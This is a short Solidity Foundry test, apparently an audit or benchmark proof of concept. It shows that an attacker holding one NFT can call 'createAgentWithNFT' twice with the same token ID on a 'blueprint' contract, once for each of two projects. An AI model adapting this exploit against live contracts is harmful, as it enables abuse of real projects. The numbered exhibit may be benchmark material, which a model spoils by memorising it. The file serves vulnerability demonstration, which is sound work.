// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L09_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker;

    function _setupNft() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        attacker = vm.addr(0xA11CE);
        nft.mint(attacker, 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupNft();
        _attacker(attacker);

        bytes32 pid1 = keccak256("project-A");
        bytes32 pid2 = keccak256("project-B");

        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(pid1, "proposalA", address(0), "server", 1);

        bool ok;
        try blueprint.createAgentWithNFT(pid2, "proposalB", address(0), "server", 1) {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        assertTrue(ok, "same tokenId cannot be reused across projects");
    }
}
